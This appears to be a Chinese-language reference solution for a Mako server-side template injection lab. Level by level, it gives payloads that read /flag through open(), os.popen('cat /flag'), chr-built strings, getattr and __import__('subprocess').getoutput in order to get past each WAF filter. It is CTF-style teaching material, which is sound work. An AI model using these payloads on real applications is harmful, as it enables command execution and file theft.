# Mako 关卡：读 `/flag` 参考解

说明：

- 容器内 Flag 在 **`/flag`**（见 `README.md`）。本地若无该文件，可把下面路径改成存在的文件做语法验证。
- 模板经 WAF 后交给 **`mako.template.Template`** 渲染；已注入与 Flask 侧一致的 **`request` / `session` / `g` / `url_for` / `get_flashed_messages` / `config` / `lipsum` / `cycler` / `joiner` / `namespace`**，便于与 Jinja 题类似的链。
- **L9 起**为「禁数字」类硬过滤，下面给出思路与占位；完整无数字常数链随环境差异较大，需自行拼接或检索公开 writeup。

---

## L1（id 0）— 无过滤

```text
${open('/flag').read()}
```

或：

```text
<%!
import os
%>
${os.popen('cat /flag').read()}
```

---

## L2（id 1）— 禁止 `${`

整段不能出现子串 **`${`**，用 **`<%!` / `<%`** 即可：

```text
<%!
import os
%>
<%
context.write(os.popen('cat /flag').read())
%>
```

---

## L3（id 2）— 盲渲染

任意**可成功编译并渲染**的模板即可返回 `correct`，例如：

```text
ok
```

读 flag 在练习模式无回显；上帝模式看「本应输出」。

---

## L4（id 3）— 禁止 `[]`

不要用切片 **`[:n]`**（含方括号）。直接读全文即可：

```text
${open('/flag').read()}
```

---

## L5（id 4）— 禁止 `'` / `"`

用 **`chr`** 拼路径与模块名，例如：

```text
${open(chr(47)+chr(102)+chr(108)+chr(97)+chr(103)).read()}
```

---

## L6（id 5）— 禁止 `_`

避免 `__builtins__` 等带下划线标识符；仍可用 **`open(chr(...))`**（与 L5 同型）：

```text
${open(chr(47)+chr(102)+chr(108)+chr(97)+chr(103)).read()}
```

---

## L7（id 6）— 禁止 `.`

不能用 `obj.attr`，用 **`getattr`** 调 `read`：

```text
${getattr(open(chr(47)+chr(102)+chr(108)+chr(97)+chr(103)), chr(114)+chr(101)+chr(97)+chr(100))()}
```

---

## L8（id 7）— 关键字子串（与 Jinja L8 同表）

模板中不能出现 **`open` / `global` / `class` / `attr`** 等子串。`getattr` 含 **`attr`**，不可用。

可用 **`__import__`** + **`subprocess.getoutput`**（模板里避免出现被禁子串；注意 **`capture_output`** 一类字符串里会含 **`data`**，需避免）：

```text
${__import__('subprocess').getoutput('cat /flag')}
```

---

## L9（id 8）— 禁止数字 `0-9`

不能写 `chr(47)` 这类数字字面量。常见做法：

- 用 **`True`/`False`/`len(())`** 等拼小整数，再经加减移位得到 `47` 等（链较长，建议脚本生成）。
- 或从 **`request`** 等上下文读入已由 GET/POST 传入的「数字字节」（若其它关未禁 `request`）。

此处不粘贴完整通杀链；掌握思路后按当前 Python 版本调试即可。

---

## L10（id 9）— 前缀 `% if False`

WAF 在题面载荷前拼接固定前缀；**仍在你提交的字符串后**接读 flag 链即可，例如（在整段通过 WAF 的前提下）：

```text
${open('/flag').read()}
```

若与 L8 叠加，需继续避开 L8 关键字（例如仍用 `subprocess.getoutput` 一类写法）。

---

## L11（id 10）— 组合过滤

禁止 **`' " + . request [ ]`**。通常配合 **URL 传参** 把字符串拆到 `request.args`；但本关子串 **`request`** 也被禁，需用 **无 `request` 字面量** 的传参方式（如从 **`session`** / **`config`** 等仍允许的上下文取参），或纯 **`chr`/`getattr`** 在无 `+`/`[]`/`"` 约束下的变形（难度高，属刻意设计）。

---

## L12（id 11）— 强字符集

在 L11 基础上再禁 **`_ . ' " \` 与数字与 `[]`**，与公开题库中「强过滤」同级；需 **编码/拼接/上下文 gadget** 组合构造，建议对照你手头的 SSTI 笔记逐字符抠。

---

## L13（id 12）— 扩展关键字与符号

黑名单含 **`_` / `.` / `'` / `\"` / `+` / `request` / `class` / `init` / `arg` / `config` / `app` / `self` / `[` / `]`**。因此模板源码里 **不能出现下划线**（无法直接写 `__import__`、`lipsum.__globals__` 等）、**不能出现点号与方括号**，也不能出现若干关键字子串（例如 **`init`** 会命中 **`print`** 里的子串——若要用 `print` 调试也会被拦，需换无 `init` 子串的内置名或走编码/拼接绕过）。

此关与同级 Jinja 一样偏 **CTF 硬关**：文档不绑定一条「必过」短 payload；建议在 **上帝模式** 下看 `template_after_waf` 与异常，对照黑名单逐项压缩字符串；若教学场景需要「必有短解」，应再收窄 L13 关键字表或允许有限字符白名单。

---

## 小结

| 关卡 | 读 `/flag` 难度小结 |
|------|---------------------|
| L1–L4 | 直接 `open` / `os.popen` 或盲关 |
| L5–L7 | `chr` / `getattr` 规避引号与点号 |
| L8 | 避开 `open`/`attr` 等，用 `__import__('subprocess').getoutput` 等 |
| L9+ | CTF 级过滤，需专门绕过链；上表给方向与示例 |

若你希望 **L9–L12 在默认 Python 3.10 下必有短解**，需要再放宽对应 `apply_waf` 规则或增加可用上下文；可单独说明期望难度曲线再改一版题库。
